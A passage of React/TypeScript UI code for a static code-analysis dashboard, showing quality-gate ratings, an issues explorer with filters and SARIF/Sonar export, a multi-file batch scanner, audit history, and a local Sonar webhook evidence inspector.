                  <CardContent className="p-5">
                    <div className="flex items-center justify-between">
                      <span className="text-xs font-semibold text-slate-400 uppercase tracking-wider">
                        Maintainability
                      </span>
                      <Flame className="w-4 h-4 text-amber-400" />
                    </div>
                    <div className="flex items-center justify-between mt-3">
                      <div>
                        <div className="text-2xl font-extrabold text-white">
                          {report.counts.codeSmells}
                        </div>
                        <div className="text-xs text-slate-400">
                          Code Smells • {report.technicalDebtMin}m debt
                        </div>
                      </div>
                      <div
                        className={`w-12 h-12 rounded-xl border flex items-center justify-center text-xl font-black ${getRatingColor(
                          report.ratings.maintainability
                        )}`}
                      >
                        {report.ratings.maintainability}
                      </div>
                    </div>
                  </CardContent>
                </Card>

                {/* 4. Security Hotspots */}
                <Card>
                  <CardContent className="p-5">
                    <div className="flex items-center justify-between">
                      <span className="text-xs font-semibold text-slate-400 uppercase tracking-wider">
                        Security Hotspots
                      </span>
                      <ShieldCheck className="w-4 h-4 text-cyan-400" />
                    </div>
                    <div className="flex items-center justify-between mt-3">
                      <div>
                        <div className="text-2xl font-extrabold text-white">
                          {report.counts.securityHotspots}
                        </div>
                        <div className="text-xs text-slate-400">To Review</div>
                      </div>
                      <div
                        className={`w-12 h-12 rounded-xl border flex items-center justify-center text-xl font-black ${getRatingColor(
                          report.ratings.hotspots
                        )}`}
                      >
                        {report.ratings.hotspots}
                      </div>
                    </div>
                  </CardContent>
                </Card>
              </div>

              {/* Code Complexity & Size Bar */}
              <div className="bg-navy-900 border border-navy-800 rounded-xl p-4 grid grid-cols-2 sm:grid-cols-3 lg:grid-cols-6 gap-4 text-center">
                <div>
                  <div className="text-xs text-slate-400">Lines of Code</div>
                  <div className="text-base font-bold text-white font-mono mt-0.5">
                    {report.linesOfCode}
                  </div>
                </div>
                <div>
                  <div className="text-xs text-slate-400">Cyclomatic Complexity</div>
                  <div
                    className={`text-base font-bold font-mono mt-0.5 ${
                      report.cyclomaticComplexity > 15 ? "text-amber-400" : "text-emerald-400"
                    }`}
                  >
                    {report.cyclomaticComplexity}
                  </div>
                </div>
                <div>
                  <div className="text-xs text-slate-400">Cognitive Complexity</div>
                  <div className="text-base font-bold text-white font-mono mt-0.5">
                    {report.cognitiveComplexity}
                  </div>
                </div>
                <div>
                  <div className="text-xs text-slate-400">Comments / Blank</div>
                  <div className="text-base font-bold text-white font-mono mt-0.5">
                    {report.commentLines} / {report.blankLines}
                  </div>
                </div>
                <div>
                  <div className="text-xs text-slate-400">Technical Debt</div>
                  <div className="text-base font-bold text-amber-400 font-mono mt-0.5">
                    {report.technicalDebtMin} min
                  </div>
                </div>
                <div>
                  <div className="text-xs text-slate-400">Debt Ratio</div>
                  <div
                    className={`text-base font-bold font-mono mt-0.5 ${
                      report.technicalDebtRatio <= 5 ? "text-emerald-400" : "text-rose-400"
                    }`}
                  >
                    {report.technicalDebtRatio}%
                  </div>
                </div>
              </div>

              {/* Issues Explorer */}
              <Card>
                <CardHeader>
                  <div className="flex flex-col md:flex-row md:items-center justify-between w-full gap-3">
                    <div>
                      <CardTitle>Issues & Rule Violations ({filteredIssues.length})</CardTitle>
                      <CardDescription>
                        Explore detected vulnerabilities, bugs, code smells, and remediation steps.
                      </CardDescription>
                    </div>

                    {/* Filter controls */}
                    <div className="flex items-center gap-2 flex-wrap">
                      <div className="flex items-center gap-1 bg-navy-950 border border-navy-800 rounded-lg px-2 py-1 text-xs">
                        <Filter className="w-3.5 h-3.5 text-slate-400" />
                        <select
                          aria-label="Filter issues by category"
                          value={filterCategory}
                          onChange={(e) => setFilterCategory(e.target.value)}
                          className="bg-transparent text-slate-200 focus:outline-none"
                        >
                          <option value="ALL">All Categories</option>
                          <option value="VULNERABILITY">Vulnerabilities</option>
                          <option value="BUG">Bugs</option>
                          <option value="SECURITY_HOTSPOT">Security Hotspots</option>
                          <option value="CODE_SMELL">Code Smells</option>
                        </select>
                      </div>

                      <div className="flex items-center gap-1 bg-navy-950 border border-navy-800 rounded-lg px-2 py-1 text-xs">
                        <select
                          aria-label="Filter issues by severity"
                          value={filterSeverity}
                          onChange={(e) => setFilterSeverity(e.target.value)}
                          className="bg-transparent text-slate-200 focus:outline-none"
                        >
                          <option value="ALL">All Severities</option>
                          <option value="BLOCKER">Blocker</option>
                          <option value="CRITICAL">Critical</option>
                          <option value="MAJOR">Major</option>
                          <option value="MINOR">Minor</option>
                          <option value="INFO">Info</option>
                        </select>
                      </div>

                      {/* Export buttons */}
                      <div className="flex items-center gap-1.5 pl-1 border-l border-navy-800">
                        <Button
                          size="sm"
                          variant="outline"
                          onClick={() => handleExportSarif(report, report.fileName.replace(/\.[^/.]+$/, ""))}
                          className="h-7 text-[11px] gap-1 px-2.5 text-slate-300 hover:text-white"
                        >
                          <Download className="w-3 h-3 text-cyan-400" />
                          SARIF
                        </Button>
                        <Button
                          size="sm"
                          variant="outline"
                          onClick={() => handleExportSonarGeneric(report, report.fileName.replace(/\.[^/.]+$/, ""))}
                          className="h-7 text-[11px] gap-1 px-2.5 text-slate-300 hover:text-white"
                        >
                          <Download className="w-3 h-3 text-brand-400" />
                          Sonar JSON
                        </Button>
                      </div>
                    </div>
                  </div>
                </CardHeader>

                <CardContent className="space-y-3">
                  {filteredIssues.length === 0 ? (
                    <div className="text-center py-10 text-slate-400">
                      <CheckCircle2 className="w-10 h-10 text-emerald-400 mx-auto mb-2 opacity-80" />
                      <p className="font-semibold text-white">No rule violations matching filter</p>
                      <p className="text-xs text-slate-500 mt-1">Codebase meets clean code standards.</p>
                    </div>
                  ) : (
                    filteredIssues.map((issue) => {
                      const isExpanded = expandedIssue === issue.id;
                      return (
                        <div
                          key={issue.id}
                          className="border border-navy-800 rounded-xl bg-navy-950/50 overflow-hidden transition"
                        >
                          <button
                            type="button"
                            aria-expanded={isExpanded}
                            onClick={() => setExpandedIssue(isExpanded ? null : issue.id)}
                            className="w-full text-left p-4 flex items-center justify-between cursor-pointer hover:bg-navy-800/40 transition gap-3 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-brand-500/40"
                          >
                            <div className="flex items-center gap-3 min-w-0">
                              <span className="shrink-0">{getSeverityBadge(issue.severity)}</span>
                              <div className="min-w-0">
                                <div className="flex items-center gap-2 flex-wrap">
                                  <span className="font-mono text-xs text-brand-400 font-semibold">
                                    {issue.ruleId}
                                  </span>
                                  {issue.cweId && (
                                    <span className="text-[10px] px-1.5 py-0.5 rounded bg-slate-800 text-slate-300 font-mono">
                                      {issue.cweId}
                                    </span>
                                  )}
                                  <span className="text-xs font-semibold text-white truncate">
                                    {issue.title}
                                  </span>
                                </div>
                                <p className="text-xs text-slate-400 mt-0.5 truncate">
                                  {issue.message}
                                </p>
                              </div>
                            </div>

                            <div className="flex items-center gap-3 shrink-0">
                              <div className="text-right hidden sm:block">
                                <div className="text-xs font-mono text-slate-300">
                                  Line {issue.line}
                                </div>
                                <div className="text-[10px] text-amber-400">
                                  +{issue.effortMin}m debt
                                </div>
                              </div>
                              {isExpanded ? (
                                <ChevronDown className="w-4 h-4 text-slate-400" />
                              ) : (
                                <ChevronRight className="w-4 h-4 text-slate-400" />
                              )}
                            </div>
                          </button>

                          {isExpanded && (
                            <div className="p-4 border-t border-navy-800 bg-navy-900/60 space-y-3 text-xs">
                              <div>
                                <span className="font-semibold text-slate-300">Code Snippet:</span>
                                <div className="mt-1 p-2.5 rounded bg-navy-950 border border-navy-800 font-mono text-rose-300 overflow-x-auto">
                                  <span className="text-slate-500 mr-3">{issue.line} |</span>
                                  {issue.snippet}
                                </div>
                              </div>

                              <div>
                                <span className="font-semibold text-emerald-400">
                                  Remediation Guidance:
                                </span>
                                <p className="mt-1 text-slate-300 leading-relaxed bg-navy-950 p-2.5 rounded border border-navy-800">
                                  {issue.remediation}
                                </p>
                              </div>

                              <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-2 pt-2 border-t border-navy-800">
                                <span className="text-[11px] text-slate-400">
                                  Rule Reference: <code className="text-brand-400">{issue.ruleId}</code> • Severity: <span className="font-semibold text-white">{issue.severity}</span>
                                </span>

                                <span className="text-[11px] text-slate-400">Review manually before creating a finding record.</span>
                              </div>
                            </div>
                          )}
                        </div>
                      );
                    })
                  )}
                </CardContent>
              </Card>
            </div>
          )}
        </>
      )}

      {/* Tab 2: Multi-File Batch Project Scanner */}
      {activeTab === "batch" && (
        <CodeAnalysisBatchTab
          batchProjectName={batchProjectName}
          onBatchProjectNameChange={setBatchProjectName}
          selectedTargetId={selectedTargetId}
          onSelectedTargetIdChange={setSelectedTargetId}
          targets={targets}
          batchFiles={batchFiles}
          setBatchFiles={setBatchFiles}
          batchLoading={batchLoading}
          batchReport={batchReport}
          evidenceDigest={batchResult?.sha256}
          canOperate={canOperate}
          onRunBatchAnalysis={handleRunBatchAnalysis}
          onExportSarif={handleExportSarif}
          onExportSonarGeneric={handleExportSonarGeneric}
        />
      )}

      {activeTab === "webhook" && <SonarEvidenceTab />}

      {/* Tab 3: Historical Audits */}
      {activeTab === "history" && (
        <CodeAnalysisHistoryTab
          history={history}
          historyLoading={historyLoading}
          historyUnavailable={historyUnavailable}
          historyTruncated={historyTruncated}
          onRetry={() => void fetchHistory()}
          historyTargetFilter={historyTargetFilter}
          targets={targets}
          canAdmin={canAdmin}
          clearingHistory={clearingHistory}
          deletingAuditId={deletingAuditId}
          onFilterChange={(newFilter) => {
            historyFilterRef.current = newFilter;
            setHistoryTargetFilter(newFilter);
            void fetchHistory(newFilter);
          }}
          onOpenClearAll={() => setConfirmClearAllOpen(true)}
          onInspectAudit={setInspectingAudit}
          onDeleteAudit={handleDeleteAudit}
        />
      )}

      {/* Historical Audit Inspection Modal */}
      {inspectingAudit && (
        <AuditInspectionModal
          inspectingAudit={inspectingAudit}
          onClose={() => setInspectingAudit(null)}
          canAdmin={canAdmin}
          onDeleteAudit={handleDeleteAudit}
          onExportRecord={() => downloadFile(JSON.stringify(inspectingAudit, null, 2), "analysis-record.json")}
          getSeverityBadge={getSeverityBadge}
        />
      )}

      <Modal
        isOpen={confirmClearAllOpen}
        onClose={() => setConfirmClearAllOpen(false)}
        title="Clear All Code Analysis Audits"
        description="Permanently delete all historical SAST & Code Quality records in this workspace."
      >
        <div className="space-y-4">
          <p className="text-xs text-slate-300 leading-relaxed">
            Are you sure you want to clear all historical code analysis records? This action cannot be undone.
          </p>
          <div className="flex items-center justify-end gap-2">
            <Button variant="ghost" size="sm" onClick={() => setConfirmClearAllOpen(false)}>
              Cancel
            </Button>
            <Button variant="danger" size="sm" isLoading={clearingHistory} onClick={handleClearAllAudits}>
              Clear All Audits
            </Button>
          </div>
        </div>
      </Modal>
      </div>
    </div>
  );
}

type BatchFileEntry = SourceFilePayload & { _uid?: string };

function CodeAnalysisBatchTab({
  batchProjectName,
  onBatchProjectNameChange,
  selectedTargetId,
  onSelectedTargetIdChange,
  targets,
  batchFiles,
  setBatchFiles,
  batchLoading,
  batchReport,
  evidenceDigest,
  canOperate,
  onRunBatchAnalysis,
  onExportSarif,
  onExportSonarGeneric,
}: {
  batchProjectName: string;
  onBatchProjectNameChange: (v: string) => void;
  selectedTargetId: string;
  onSelectedTargetIdChange: (v: string) => void;
  targets: { id: string; name: string }[];
  batchFiles: BatchFileEntry[];
  setBatchFiles: React.Dispatch<React.SetStateAction<BatchFileEntry[]>>;
  batchLoading: boolean;
  batchReport: BatchAnalysisReport | null;
  evidenceDigest?: string;
  canOperate: boolean;
  onRunBatchAnalysis: () => Promise<void>;
  onExportSarif: (report: BatchAnalysisReport, name: string) => void;
  onExportSonarGeneric: (report: BatchAnalysisReport, name: string) => void;
}) {
  return (
    <div className="space-y-6">
      <Card>
        <CardHeader>
          <div className="flex flex-col md:flex-row md:items-center justify-between w-full gap-3">
            <div>
              <CardTitle className="flex items-center gap-2">
                <FolderTree className="w-5 h-5 text-brand-400" />
                Multi-File Project &amp; Microservices SAST Workspace
              </CardTitle>
              <CardDescription>
                Audit complete project trees, microservices, and multi-file codebases in a single unified analysis pass.
              </CardDescription>
            </div>
            <div className="flex items-center gap-2">
              <button
                type="button"
                onClick={() => setBatchFiles(BATCH_PRESET_FILES.map((f, i) => ({ ...f, _uid: `preset-${i}-${Date.now()}` })))}
                className="min-h-[44px] sm:min-h-0 text-xs px-3 py-1.5 rounded-lg bg-navy-800 hover:bg-navy-700 text-slate-300 border border-navy-700 transition"
              >
                Reset Microservices Preset
              </button>
              <Button
                size="sm"
                variant="secondary"
                disabled={batchFiles.length >= 50}
                onClick={() =>
                  setBatchFiles([
                    ...batchFiles,
                    {
                      _uid: `file-${Date.now()}-${batchFiles.length}`,
                      path: `src/module_${batchFiles.length + 1}.ts`,
                      language: "typescript",
                      content: "// New source file\nexport function example() {\n  return true;\n}",
                    },
                  ])
                }
                className="gap-1.5 text-xs"
              >
                <FilePlus className="w-3.5 h-3.5" /> Add File
              </Button>
            </div>
          </div>
        </CardHeader>
        <CardContent className="space-y-4">
          <div className="grid grid-cols-1 sm:grid-cols-2 gap-3">
            <div>
              <label htmlFor="batch-project-name" className="block text-[11px] font-semibold text-slate-400 uppercase tracking-wider mb-1">
                Project / Repository Name
              </label>
              <input
                id="batch-project-name"
                type="text"
                value={batchProjectName}
                onChange={(e) => onBatchProjectNameChange(e.target.value)}
                className="w-full bg-navy-950 border border-navy-800 rounded-lg px-3 py-1.5 text-xs text-slate-200 focus:outline-none focus:border-brand-500"
                placeholder="e.g. Fintech Microservices"
              />
            </div>

            <div>
              <label htmlFor="batch-target-id" className="block text-[11px] font-semibold text-slate-400 uppercase tracking-wider mb-1">
                Attach Monitored Target (Optional)
              </label>
              <select
                id="batch-target-id"
                value={selectedTargetId}
                onChange={(e) => onSelectedTargetIdChange(e.target.value)}
                className="w-full bg-navy-950 border border-navy-800 rounded-lg px-3 py-1.5 text-xs text-slate-200 focus:outline-none focus:border-brand-500"
              >
                <option value="">No Target Attached (Standalone Project)</option>
                {targets.map((t) => (
                  <option key={t.id} value={t.id}>
                    {t.name}
                  </option>
                ))}
              </select>
            </div>
          </div>

          <div className="space-y-3">
            <div className="text-xs font-semibold text-slate-300 flex items-center justify-between">
              <span>Project Files ({batchFiles.length})</span>
              <span className="text-slate-500 text-[11px]">Capped at 50 files per batch</span>
            </div>

            {batchFiles.map((f, idx) => (
              <div
                key={f._uid || idx}
                className="p-3 rounded-lg bg-navy-950/60 border border-navy-800 space-y-2.5"
              >
                <div className="flex flex-wrap items-center justify-between gap-2">
                  <div className="flex items-center gap-2 flex-1 min-w-0">
                    <span className="text-xs text-slate-500 font-mono shrink-0">#{idx + 1}</span>
                    <input
                      type="text"
                      aria-label={`Batch file ${idx + 1} path`}
                      value={f.path}
                      onChange={(e) => {
                        const val = e.target.value;
                        setBatchFiles((prev) =>
                          prev.map((item, i) => (i === idx ? { ...item, path: val } : item))
                        );
                      }}
                      placeholder="file/path.ts"
                      className="flex-1 min-w-0 bg-navy-900 border border-navy-800 rounded px-2.5 py-1 text-xs text-white font-mono focus:outline-none focus:border-brand-500"
                    />
                  </div>

                  <select
                    aria-label={`Batch file ${idx + 1} language`}
                    value={f.language || "typescript"}
                    onChange={(e) => {
                      const val = e.target.value;
                      setBatchFiles((prev) =>
                        prev.map((item, i) => (i === idx ? { ...item, language: val } : item))
                      );
                    }}
                    className="bg-navy-900 border border-navy-800 rounded px-2 py-1 text-xs text-slate-300 focus:outline-none"
                  >
                    <option value="typescript">TypeScript</option>
                    <option value="javascript">JavaScript</option>
                    <option value="python">Python</option>
                    <option value="go">Go</option>
                    <option value="java">Java</option>
                    <option value="bash">Bash</option>
                    <option value="dockerfile">Dockerfile</option>
                  </select>

                  {batchFiles.length > 1 && (
                    <button
                      type="button"
                      onClick={() => setBatchFiles(batchFiles.filter((_, i) => i !== idx))}
                      className="text-slate-500 hover:text-red-400 p-1 min-h-[44px] min-w-[44px] flex items-center justify-center"
                      title="Remove file"
                      aria-label={`Remove file ${f.path || idx + 1}`}
                    >
                      <Trash2 className="w-3.5 h-3.5" />
                    </button>
                  )}
                </div>

                <textarea
                  rows={5}
                  value={f.content}
                  onChange={(e) => {
                    const val = e.target.value;
                    setBatchFiles((prev) =>
                      prev.map((item, i) => (i === idx ? { ...item, content: val } : item))
                    );
                  }}
                  className="w-full font-mono text-xs bg-navy-950 border border-navy-800 rounded p-2.5 text-emerald-400 focus:outline-none focus:border-brand-500"
                />
              </div>
            ))}
          </div>

          <div className="pt-2 flex justify-end">
            <Button
              onClick={onRunBatchAnalysis}
              disabled={!canOperate || batchLoading || batchFiles.length === 0}
              title={!canOperate ? "OPERATOR or ADMIN role required for batch SAST" : undefined}
              className="flex items-center gap-2 px-6"
            >
              {batchLoading ? (
                <>
                  <div className="w-4 h-4 border-2 border-white/20 border-t-white rounded-full animate-spin" />
                  Analyzing {batchFiles.length} Project Files...
                </>
              ) : (
                <>
                  <Play className="w-4 h-4 fill-white" /> Run Batch Project SAST
                </>
              )}
            </Button>
          </div>
        </CardContent>
      </Card>

      {batchReport && (
        <div className="space-y-6 animate-in fade-in duration-300">
          <p className="text-xs break-all text-slate-400">Supplied-input SHA-256: {evidenceDigest}. Not a repository commit or release approval.</p>
          <div
            className={`p-5 rounded-xl border flex flex-col md:flex-row md:items-center justify-between gap-4 ${
              batchReport.qualityGate === "PASSED"
                ? "bg-emerald-950/30 border-emerald-500/30"
                : "bg-rose-950/30 border-rose-500/30"
            }`}
          >
            <div className="flex items-center gap-3">
              <div
                className={`p-3 rounded-lg ${
                  batchReport.qualityGate === "PASSED"
                    ? "bg-emerald-500/10 text-emerald-400"
                    : "bg-rose-500/10 text-rose-400"
                }`}
              >
                {batchReport.qualityGate === "PASSED" ? (
                  <CheckCircle2 className="w-8 h-8" />
                ) : (
                  <XCircle className="w-8 h-8" />
                )}
              </div>
              <div>
                <div className="flex items-center gap-2">
                  <span className="text-xs uppercase tracking-wider text-slate-400 font-semibold">
                    Local multi-file quality gate
                  </span>
                  <span
                    className={`text-xs px-2 py-0.5 rounded font-bold uppercase ${
                      batchReport.qualityGate === "PASSED"
                        ? "bg-emerald-500 text-white"
                        : "bg-rose-600 text-white"
                    }`}
                  >
                    {batchReport.qualityGate}
                  </span>
                </div>
                <h2 className="text-lg font-bold text-white mt-0.5">
                  {batchReport.projectName} ({batchReport.totalFiles} files inspected)
                </h2>
              </div>
            </div>

            <div className="flex flex-wrap items-center gap-3">
              {batchReport.qualityGateConditions.map((cond) => (
                <div
                  key={cond.metric}
                  className="px-3 py-1.5 rounded-lg bg-navy-900/80 border border-navy-800 text-xs flex items-center gap-2"
                >
                  {cond.passed ? (
                    <CheckCircle2 className="w-3.5 h-3.5 text-emerald-400 shrink-0" />
                  ) : (
                    <XCircle className="w-3.5 h-3.5 text-rose-400 shrink-0" />
                  )}
                  <div>
                    <div className="text-[10px] text-slate-400">{cond.metric}</div>
                    <div
                      className={`font-mono font-bold ${
                        cond.passed ? "text-emerald-400" : "text-rose-400"
                      }`}
                    >
                      {cond.actual} / limit {cond.threshold}
                    </div>
                  </div>
                </div>
              ))}
            </div>
          </div>

          <div className="bg-navy-900 border border-navy-800 rounded-xl p-4 grid grid-cols-2 sm:grid-cols-3 lg:grid-cols-6 gap-4 text-center">
            <div>
              <div className="text-xs text-slate-400">Total LOC</div>
              <div className="text-base font-bold text-white font-mono mt-0.5">
                {batchReport.totalLinesOfCode}
              </div>
            </div>
            <div>
              <div className="text-xs text-slate-400">Avg Complexity</div>
              <div className="text-base font-bold text-emerald-400 font-mono mt-0.5">
                {batchReport.averageCyclomaticComplexity}
              </div>
            </div>
            <div>
              <div className="text-xs text-slate-400">Max Complexity</div>
              <div className="text-base font-bold text-amber-400 font-mono mt-0.5">
                {batchReport.maxCyclomaticComplexity}
              </div>
            </div>
            <div>
              <div className="text-xs text-slate-400">Total Technical Debt</div>
              <div className="text-base font-bold text-amber-400 font-mono mt-0.5">
                {batchReport.totalTechnicalDebtMin} min
              </div>
            </div>
            <div>
              <div className="text-xs text-slate-400">Debt Ratio</div>
              <div className="text-base font-bold text-white font-mono mt-0.5">
                {batchReport.projectTechnicalDebtRatio}%
              </div>
            </div>
            <div>
              <div className="text-xs text-slate-400">Total Issues</div>
              <div className="text-base font-bold text-rose-400 font-mono mt-0.5">
                {batchReport.counts.totalIssues}
              </div>
            </div>
          </div>

          <div className="space-y-3">
            <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-2">
              <h3 className="text-sm font-semibold text-white">File Audit Breakdown</h3>
              <div className="flex items-center gap-2">
                <Button
                  size="sm"
                  variant="outline"
                  onClick={() => onExportSarif(batchReport, "veydris_batch_project")}
                  className="h-7 text-[11px] gap-1 px-2.5 text-slate-300 hover:text-white"
                >
                  <Download className="w-3 h-3 text-cyan-400" />
                  Export Project SARIF
                </Button>
                <Button
                  size="sm"
                  variant="outline"
                  onClick={() => onExportSonarGeneric(batchReport, "veydris_batch_project")}
                  className="h-7 text-[11px] gap-1 px-2.5 text-slate-300 hover:text-white"
                >
                  <Download className="w-3 h-3 text-brand-400" />
                  Export Sonar JSON
                </Button>
              </div>
            </div>
            <div className="grid grid-cols-1 md:grid-cols-3 gap-4">
              {batchReport.fileReports.map((fr) => (
                <Card key={fr.fileName} className="bg-navy-950/60 border-navy-800">
                  <CardContent className="p-4 space-y-3">
                    <div className="flex items-center justify-between">
                      <span
                        className={`px-2 py-0.5 rounded text-[10px] font-bold uppercase ${
                          fr.qualityGate === "PASSED"
                            ? "bg-emerald-500/10 text-emerald-400 border border-emerald-500/20"
                            : "bg-rose-500/10 text-rose-400 border border-rose-500/20"
                        }`}
                      >
                        {fr.qualityGate}
                      </span>
                      <span className="text-[10px] text-slate-400 font-mono">{fr.linesOfCode} LOC</span>
                    </div>

                    <div className="font-mono text-xs text-white truncate" title={fr.fileName}>
                      {fr.fileName}
                    </div>

                    <div className="text-xs text-slate-400 flex items-center justify-between pt-2 border-t border-navy-800">
                      <span>
                        Ratings: <strong className="text-emerald-400">{fr.ratings.security}</strong> /{" "}
                        <strong className="text-rose-400">{fr.ratings.reliability}</strong> /{" "}
                        <strong className="text-amber-400">{fr.ratings.maintainability}</strong>
                      </span>
                      <span className="text-rose-400 font-semibold">{fr.counts.totalIssues} issues</span>
                    </div>
                  </CardContent>
                </Card>
              ))}
            </div>
          </div>
        </div>
      )}
    </div>
  );
}

function CodeAnalysisHistoryTab({
  history,
  historyLoading,
  historyUnavailable,
  historyTruncated,
  onRetry,
  historyTargetFilter,
  targets,
  canAdmin,
  clearingHistory,
  deletingAuditId,
  onFilterChange,
  onOpenClearAll,
  onInspectAudit,
  onDeleteAudit,
}: {
  history: PersistedAuditRecord[];
  historyLoading: boolean;
  historyUnavailable: boolean;
  historyTruncated: boolean;
  onRetry: () => void;
  historyTargetFilter: string;
  targets: { id: string; name: string }[];
  canAdmin: boolean;
  clearingHistory: boolean;
  deletingAuditId: string | null;
  onFilterChange: (targetId: string) => void;
  onOpenClearAll: () => void;
  onInspectAudit: (record: PersistedAuditRecord) => void;
  onDeleteAudit: (id: string) => Promise<void>;
}) {
  return (
    <Card>
      <CardHeader>
        <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-3 w-full">
          <div>
            <CardTitle>Historical Code Quality &amp; SAST Audits</CardTitle>
            <CardDescription>
              Review up to 20 recent records. Saved issue metadata is limited to 500 entries per analysis; source snippets are not returned.
            </CardDescription>
          </div>
          <div className="flex items-center gap-2 flex-wrap">
            <select
              aria-label="Filter audit history by target"
              value={historyTargetFilter}
              onChange={(e) => onFilterChange(e.target.value)}
              className="bg-navy-950 border border-navy-800 rounded-lg px-2.5 py-1.5 text-xs text-slate-200 focus:outline-none focus:border-brand-500"
            >
              <option value="">Scope: Workspace, including standalone analyses</option>
              {targets.map((t) => (
                <option key={t.id} value={t.id}>
                  Target: {t.name}
                </option>
              ))}
            </select>

            {canAdmin && history.length > 0 && (
              <Button
                variant="outline"
                size="sm"
                disabled={clearingHistory}
                onClick={onOpenClearAll}
                className="gap-1.5 text-xs text-rose-400 hover:text-rose-300 border-rose-500/30 hover:bg-rose-500/10 shrink-0"
              >
                <Trash2 className="w-3.5 h-3.5" />
                {clearingHistory ? "Clearing..." : "Clear All Audits"}
              </Button>
            )}
          </div>
        </div>
      </CardHeader>
      <CardContent>
        {historyLoading && (
          <div className="text-center py-12 text-slate-400 text-xs">Loading code analysis audit history...</div>
        )}
        {historyUnavailable && <p role="alert" className="p-3 text-sm text-rose-300">History unavailable. <button type="button" onClick={onRetry} className="underline">Retry</button></p>}
        {historyTruncated && <p className="pb-3 text-xs text-slate-400">More records exist; only the latest 20 are returned.</p>}
        {!historyLoading && !historyUnavailable && history.length === 0 && (
          <div className="text-center py-12 text-slate-400">
            <FileCode className="w-10 h-10 mx-auto mb-2 opacity-50" />
            <p>No code quality analysis runs recorded yet.</p>
            <p className="text-xs text-slate-500 mt-1">Run an analysis in the workspace to save records.</p>
          </div>
        )}
        {!historyLoading && history.length > 0 && (
          <div className="overflow-x-auto">
            <table className="w-full text-left text-xs">
              <thead className="border-b border-navy-800 text-slate-400 uppercase tracking-wider font-semibold">
                <tr>
                  <th className="pb-3">Source / File</th>
                  <th className="pb-3">Quality Gate</th>
                  <th className="pb-3">LOC</th>
                  <th className="pb-3">Complexity</th>
                  <th className="pb-3">Ratings (S/R/M)</th>
                  <th className="pb-3">Issues Breakdown</th>
                  <th className="pb-3">Analyzed At</th>
                  <th className="pb-3 text-right">Actions</th>
                </tr>
              </thead>
              <tbody className="divide-y divide-navy-800/50">
                {history.map((record) => (
                  <tr key={record.id} className="hover:bg-navy-800/30">
                    <td className="py-3 font-mono text-slate-200">
                      <div>{record.fileName}</div>
                      {record.target && (
                        <span className="text-[10px] text-brand-400">
                          Target: {record.target.name}
                        </span>
                      )}
                    </td>
                    <td className="py-3">
                      <span
                        className={`px-2 py-0.5 rounded text-[10px] font-bold uppercase ${
                          record.qualityGate === "PASSED"
                            ? "bg-emerald-500/10 text-emerald-400 border border-emerald-500/20"
                            : "bg-rose-500/10 text-rose-400 border border-rose-500/20"
                        }`}
                      >
                        {record.qualityGate}
                      </span>
                    </td>
                    <td className="py-3 font-mono text-slate-300">{record.linesOfCode}</td>
                    <td className="py-3 font-mono text-slate-300">
                      {record.cyclomaticComplexity}
                    </td>
                    <td className="py-3 font-mono font-bold">
                      <span className="text-emerald-400">{record.securityRating}</span> /{" "}
                      <span className="text-rose-400">{record.reliabilityRating}</span> /{" "}
                      <span className="text-amber-400">{record.maintainabilityRating}</span>
                    </td>
                    <td className="py-3 text-slate-400">
                      <span className="text-rose-400">{record.vulnsCount}v</span> •{" "}
                      <span className="text-amber-400">{record.bugsCount}b</span> •{" "}
                      <span className="text-slate-300">{record.smellsCount}s</span>
                    </td>
                    <td className="py-3 text-slate-400">
                      {new Date(record.analyzedAt).toLocaleString()}
                    </td>
                    <td className="py-3 text-right">
                      <div className="flex items-center justify-end gap-1.5">
                        <Button
                          size="sm"
                          variant="outline"
                          onClick={() => onInspectAudit(record)}
                          className="h-7 px-2 text-[11px] gap-1 text-slate-300 hover:text-white"
                          title="Inspect audit details"
                        >
                          <Eye className="w-3 h-3 text-brand-400" />
                          Inspect
                        </Button>
                        {canAdmin && (
                          <Button
                            size="sm"
                            variant="ghost"
                            disabled={deletingAuditId === record.id}
                            onClick={() => onDeleteAudit(record.id)}
                            className="h-7 w-7 p-0 text-slate-400 hover:text-rose-400"
                            title="Delete record"
                          >
                            <Trash2 className="w-3.5 h-3.5" />
                          </Button>
                        )}
                      </div>
                    </td>
                  </tr>
                ))}
              </tbody>
            </table>
          </div>
        )}
      </CardContent>
    </Card>
  );
}

function SonarEvidenceTab() {
  const [text, setText] = useState("");
  const [evidence, setEvidence] = useState<ReturnType<typeof inspectSonarEvidence> | null>(null);
  const [error, setError] = useState("");
  const inspect = () => {
    setEvidence(null);
    setError("");
    try { setEvidence(inspectSonarEvidence(text)); }
    catch (err) { setError(err instanceof Error ? err.message : "Invalid report."); }
  };
  return <Card>
    <CardHeader>
      <CardTitle>Sonar quality gate evidence</CardTitle>
      <CardDescription>Inspect a Sonar webhook JSON payload from an authorized analysis. Live integration is paused.</CardDescription>
    </CardHeader>
    <CardContent className="space-y-4 text-sm">
      <p className="text-slate-300">Local inspection only. No upload, signature verification, target association, or saved audit. Reported gate status is not a Veydris release verdict.</p>
      <label htmlFor="sonar-evidence" className="block text-xs font-medium">Webhook JSON (up to 256 KiB)</label>
      <textarea id="sonar-evidence" rows={7} maxLength={MAX_SONAR_EVIDENCE_BYTES} value={text}
        onChange={(event) => { setText(event.target.value); setEvidence(null); setError(""); }}
        spellCheck={false} className="w-full rounded-lg bg-navy-950 border border-navy-700 p-3 font-mono text-xs" />
      <div className="flex flex-wrap gap-2">
        <Button onClick={inspect} disabled={!text.trim()}>Inspect report</Button>
        <Button variant="outline" onClick={() => { setText(""); setEvidence(null); setError(""); }}>Clear</Button>
      </div>
      {error && <p role="alert" className="text-rose-300 break-words">{error}</p>}
      {evidence && <section aria-label="Reported evidence" className="space-y-3" aria-live="polite">
        <Badge variant="neutral">Unverified provenance</Badge>
        <dl className="grid grid-cols-1 sm:grid-cols-2 gap-3 break-words text-xs">
          <div><dt>Project</dt><dd>{evidence.projectKey}</dd></div>
          <div><dt>Revision</dt><dd>{evidence.revision ?? "Not supplied"}</dd></div>
          <div><dt>Analysis timestamp</dt><dd>{evidence.analysedAt}</dd></div>
          <div><dt>Background task</dt><dd>{evidence.taskStatus}</dd></div>
          <div><dt>Reported gate</dt><dd>{evidence.reportedGate}</dd></div>
          <div><dt>Task ID</dt><dd>{evidence.taskId ?? "Not supplied"}</dd></div>
        </dl>
        <div className="overflow-x-auto"><table className="w-full text-left text-xs">
          <caption className="text-left pb-2">Reported conditions (not independently evaluated)</caption>
